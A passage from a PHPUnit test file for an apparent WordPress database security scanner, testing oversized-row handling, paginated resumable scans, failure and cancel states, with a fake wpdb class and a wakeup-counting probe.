    }

    public function testOversizedRowsAreReportedWithoutResolvingTheirPathsOrStoppingTheScan(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->postRows = [
            ['ID' => 1, 'post_content' => 'first'],
            ['ID' => 2, 'post_content' => str_repeat('a', 17000)],
            ['ID' => 3, 'post_content' => str_repeat('b', 524289), 'post_excerpt' => str_repeat('c', 524288)],
            ['ID' => 4, 'post_content' => 'last'],
        ];
        $scanner = new DatabaseScanner($wpdb, [1], 'https://example.com/');
        $quick = $scanner->scan();
        self::assertSame(['db:posts:1', 'db:posts:2', 'db:posts:4'], $quick['inspected_paths']);
        self::assertSame('partial', $quick['status']);
        self::assertSame(3, $quick['items_scanned']);
        self::assertSame(1, $quick['unread_rows']);
        self::assertSame(['SX-DB-SIZE-001'], array_column($quick['issues'], 'rule_id'));
        self::assertSame(['db:posts:3'], array_column($quick['issues'], 'affected_path'));
        self::assertStringContainsString('1048577 bytes', $quick['issues'][0]['evidence']);
        self::assertCount(1, array_filter($wpdb->queries, static function (string $sql): bool {
            return strpos($sql, 'WHERE ID = 2') !== false && strpos($sql, 'LIMIT 1') !== false;
        }));

        $engine = new ProgressiveDatabaseScanner($scanner);
        $state = array_replace($engine->start(), ['phase' => 'posts', 'phase_index' => 1, 'cursor' => 2]);
        $first = $engine->step($state, 1);
        self::assertTrue($first['state']['phase_incomplete']);
        self::assertSame([], $first['batch']['inspected_paths']);
        $second = $engine->step($first['state'], 2);
        self::assertSame(['db:posts:4'], $second['batch']['inspected_paths']);
        self::assertSame('', $second['completed_phase']);
        self::assertSame('postmeta', $second['state']['phase']);
    }

    public function testMissingTableIsNotAnEmptyCompletedPhase(): void
    {
        $db = new DatabaseScannerFakeWpdb();
        unset($db->comments, $db->postmeta);
        $scanner = new DatabaseScanner($db);
        self::assertSame('failed', $scanner->scan()['status']);
        $engine = new ProgressiveDatabaseScanner($scanner);
        foreach ([2, 3] as $phase) {
            $result = $engine->step(array_replace($engine->start(), ['phase_index' => $phase]));
            self::assertSame('', $result['completed_phase']);
            self::assertSame('failed', $result['state']['status']);
        }
    }

    public function testTargetedRecheckQueriesOnlyTheRequestedRow(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->commentRows = [
            ['comment_ID' => 1, 'comment_content' => str_repeat('a', 17000)],
            ['comment_ID' => 2, 'comment_content' => 'requested'],
        ];
        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scanPaths(['db:comments:2']);
        self::assertSame(['db:comments:2'], $result['inspected_paths']);
        self::assertSame(1, $result['items_scanned']);
        self::assertCount(1, $wpdb->queries);
        self::assertStringContainsString('WHERE comment_ID = 2', $wpdb->queries[0]);
    }

    public function testQuickQueryFailurePreservesOtherPhasesAndIsReported(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->failDeepQueries = true;
        $wpdb->postRows = [['ID' => 12, 'post_content' => 'A normal post']];
        $scanner = new DatabaseScanner($wpdb, [1]);
        $result = $scanner->scan();
        self::assertSame('failed', $result['status']);
        self::assertStringContainsString('options', $result['error']);
        self::assertContains('db:posts:12', $result['inspected_paths']);

        $engine = new ProgressiveDatabaseScanner($scanner);
        $step = $engine->step($engine->start('quick'));
        self::assertSame('failed', $step['state']['status']);
        self::assertSame('', $step['completed_phase']);
    }

    public function testQuickPageYieldsAtDeadlineAndResumesWithoutLosingRows(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            ['option_name' => 'widget_1', 'autoload' => 'yes'],
            ['option_name' => 'widget_2', 'autoload' => 'yes'],
            ['option_name' => 'widget_3', 'autoload' => 'yes'],
        ];
        $scanner = new DatabaseScanner($wpdb, [1]);
        $result = $scanner->scan(microtime(true) - 1);
        self::assertSame('partial', $result['status']);
        self::assertSame([], $wpdb->queries);

        $engine = new ProgressiveDatabaseScanner($scanner);
        $first = $engine->step($engine->start('quick'), 250, microtime(true) - 1);
        self::assertSame('widget_1', $first['state']['cursor']);
        self::assertSame('', $first['completed_phase']);
        $next = $engine->step($first['state']);
        self::assertSame('options', $next['completed_phase']);
        self::assertSame(3, $next['state']['items_scanned']);
        self::assertSame(['db:options:widget_2', 'db:options:widget_3'], $next['batch']['inspected_paths']);
        self::assertStringContainsString('autoload IN', $wpdb->optionSql);
    }

    public function testDeepPageYieldsAtDeadlineAndResumesWithoutLosingRows(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        foreach ([1, 2, 3] as $number) {
            $wpdb->optionRows[] = ['option_name' => 'widget_' . $number, 'option_value' => 'text', 'autoload' => 'yes'];
        }
        $engine = new ProgressiveDatabaseScanner(new DatabaseScanner($wpdb, [1]));
        $first = $engine->step($engine->start('deep'), 250, microtime(true) - 1);
        self::assertSame(1, $first['state']['items_scanned']);
        self::assertSame('widget_1', $first['state']['cursor']);
        self::assertSame('', $first['completed_phase']);
        $next = $engine->step($first['state'], 250, microtime(true) + 60);
        self::assertSame('options', $next['completed_phase']);
        self::assertSame(3, $next['state']['items_scanned']);
    }

    public function testDeepScannerKeepsErrorAndCancelState(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $scanner = new DatabaseScanner($wpdb, [1], 'https://example.com/');
        $engine = new ProgressiveDatabaseScanner($scanner);

        $cancelled = $engine->cancel($engine->start());
        self::assertSame('cancelled', $engine->status($cancelled)['status']);

        $wpdb->failDeepQueries = true;
        $failed = $engine->step($engine->start());
        self::assertSame('failed', $failed['state']['status']);
        self::assertSame('Deep database scan query failed.', $failed['state']['error']);
    }
}

final class DatabaseScannerFakeWpdb
{
    /** @var string */
    public $last_error = '';

    /** @var bool */
    public $failDeepQueries = false;

    /** @var string */
    public $prefix = 'wp_';

    /** @var string */
    public $options = 'wp_options';

    /** @var string */
    public $posts = 'wp_posts';

    /** @var string */
    public $postmeta = 'wp_postmeta';

    /** @var string */
    public $comments = 'wp_comments';

    /** @var string */
    public $users = 'wp_users';

    /** @var string */
    public $usermeta = 'wp_usermeta';

    /** @var array<int,array<string,mixed>> */
    public $optionRows = [];

    /** @var array<int,array<string,mixed>> */
    public $postRows = [];

    /** @var array<int,array<string,mixed>> */
    public $postMetaRows = [];

    /** @var array<int,array<string,mixed>> */
    public $commentRows = [];

    /** @var array<int,array<string,mixed>> */
    public $adminRows = [];

    /** @var string */
    public $optionSql = '';

    /** @var array<int,string> */
    public $queries = [];

    /**
     * @return array<int,array<string,mixed>>
     */
    public function get_results(string $sql, $format = null): array
    {
        $this->queries[] = $sql;
        if (strpos($sql, 'FROM wp_options') !== false) {
            $this->optionSql = $sql;

            if (strpos($sql, 'ORDER BY option_name ASC') !== false) {
                if ($this->failDeepQueries) {
                    $this->last_error = 'forced';

                    return [];
                }

                return $this->deepRows($this->optionRows, 'option_name', $sql, true);
            }

            return array_slice($this->optionRows, 0, $this->queryLimit($sql, count($this->optionRows)));
        }

        if (strpos($sql, 'FROM wp_posts') !== false) {
            if (strpos($sql, 'ORDER BY ID ASC') !== false) {
                return $this->deepRows($this->postRows, 'ID', $sql);
            }

            return $this->postRows;
        }

        if (strpos($sql, 'FROM wp_postmeta') !== false) {
            if (strpos($sql, 'ORDER BY meta_id ASC') !== false) {
                return $this->deepRows($this->postMetaRows, 'meta_id', $sql);
            }

            return $this->postMetaRows;
        }

        if (strpos($sql, 'FROM wp_comments') !== false) {
            if (strpos($sql, 'ORDER BY comment_ID ASC') !== false) {
                return $this->deepRows($this->commentRows, 'comment_ID', $sql);
            }

            return $this->commentRows;
        }

        if (strpos($sql, 'FROM wp_users') !== false) {
            if (strpos($sql, 'ORDER BY u.ID ASC') !== false) {
                return $this->deepRows($this->adminRows, 'ID', $sql);
            }

            return $this->adminRows;
        }

        return [];
    }

    public function prepare(string $sql, ...$args): string
    {
        foreach ($args as $arg) {
            $value = "'" . str_replace("'", "''", (string) $arg) . "'";
            $sql = preg_replace('/%[sd]/', is_int($arg) ? (string) $arg : $value, $sql, 1);
        }

        return is_string($sql) ? $sql : '';
    }

    /**
     * @param array<int,array<string,mixed>> $rows
     * @return array<int,array<string,mixed>>
     */
    private function deepRows(array $rows, string $key, string $sql, bool $stringCursor = false): array
    {
        $cursor = $stringCursor ? '' : 0;
        $operator = '>';
        $pattern = $stringCursor
            ? "/WHERE option_name ([>=]) '((?:''|[^'])*)'/"
            : '/WHERE (?:u\.)?' . preg_quote($key, '/') . " ([>=]) '?(\d+)'?/";
        if (preg_match($pattern, $sql, $matches) === 1) {
            $operator = $matches[1];
            $cursor = $stringCursor ? str_replace("''", "'", $matches[2]) : (int) $matches[2];
        }
        $rows = array_values(array_filter($rows, static function (array $row) use ($key, $cursor, $stringCursor, $operator): bool {
            $comparison = $stringCursor
                ? strcmp((string) ($row[$key] ?? ''), (string) $cursor)
                : (int) ($row[$key] ?? 0) <=> (int) $cursor;
            return $operator === '=' ? $comparison === 0 : $comparison > 0;
        }));
        usort($rows, static function (array $left, array $right) use ($key, $stringCursor): int {
            return $stringCursor
                ? strcmp((string) ($left[$key] ?? ''), (string) ($right[$key] ?? ''))
                : (int) ($left[$key] ?? 0) <=> (int) ($right[$key] ?? 0);
        });
        $page = array_slice($rows, 0, $this->queryLimit($sql, count($rows)));
        if (preg_match('/CASE WHEN .*? <= (\d+) THEN/s', $sql, $bound) === 1) {
            preg_match_all('/THEN [a-z_.]+ END AS ([a-z_]+)/i', $sql, $fields);
            foreach ($page as &$row) {
                $row['scan_bytes'] = 0;
                foreach ($fields[1] as $field) {
                    $row['scan_bytes'] += strlen((string) ($row[$field] ?? ''));
                }
                if ($row['scan_bytes'] > (int) $bound[1]) {
                    foreach ($fields[1] as $field) {
                        $row[$field] = null;
                    }
                }
            }
            unset($row);
        }
        return $page;
    }

    private function queryLimit(string $sql, int $fallback): int
    {
        return preg_match('/LIMIT\s+(\d+)/i', $sql, $matches) === 1 ? (int) $matches[1] : $fallback;
    }
}

final class DatabaseScannerWakeupProbe
{
    /** @var int */
    public static $wakeups = 0;

    public function __wakeup(): void
    {
        self::$wakeups++;
    }
}
